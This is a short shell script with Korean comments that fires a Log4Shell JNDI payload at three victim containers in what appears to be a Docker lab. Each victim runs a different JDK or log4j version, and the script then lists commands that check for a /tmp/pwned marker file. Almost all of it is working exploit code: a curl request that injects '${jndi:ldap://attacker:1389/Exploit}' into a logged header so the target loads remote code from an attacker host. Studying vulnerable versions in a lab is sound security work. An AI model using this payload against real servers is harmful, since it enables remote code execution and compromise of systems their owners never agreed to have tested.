#!/bin/sh
# =======================================================
# Log4Shell 공격 트리거 (share-adda-api + RequestHeaderLogger)
# attacker 컨테이너 내부에서 실행
#
# RequestHeaderLogger 가 모든 요청의 X-Api-Version 헤더를
# Log4j 로 로깅 → JNDI lookup 발화
# =======================================================

PAYLOAD='${jndi:ldap://attacker:1389/Exploit}'

echo "============================================"
echo " Payload: ${PAYLOAD}"
echo "============================================"

echo ""
echo "=== [1] victim-v1 (JDK 8u181 / log4j 2.14.1) ==="
curl -s -o /dev/null -w "HTTP %{http_code}\n" \
  -H "X-Api-Version: ${PAYLOAD}" \
  http://victim-v1:8182/

sleep 3

echo ""
echo "=== [2] victim-v2 (JDK 8u212 / log4j 2.14.1) ==="
curl -s -o /dev/null -w "HTTP %{http_code}\n" \
  -H "X-Api-Version: ${PAYLOAD}" \
  http://victim-v2:8182/

sleep 3

echo ""
echo "=== [3] victim-v3 (JDK 11 / log4j 2.17.1) ==="
curl -s -o /dev/null -w "HTTP %{http_code}\n" \
  -H "X-Api-Version: ${PAYLOAD}" \
  http://victim-v3:8182/

sleep 3

echo ""
echo "============================================"
echo " 검증 명령어:"
echo "   docker logs attacker"
echo "   docker exec victim-v1 cat /tmp/pwned"
echo "   docker exec victim-v2 cat /tmp/pwned"
echo "   docker exec victim-v3 cat /tmp/pwned"
echo "============================================"
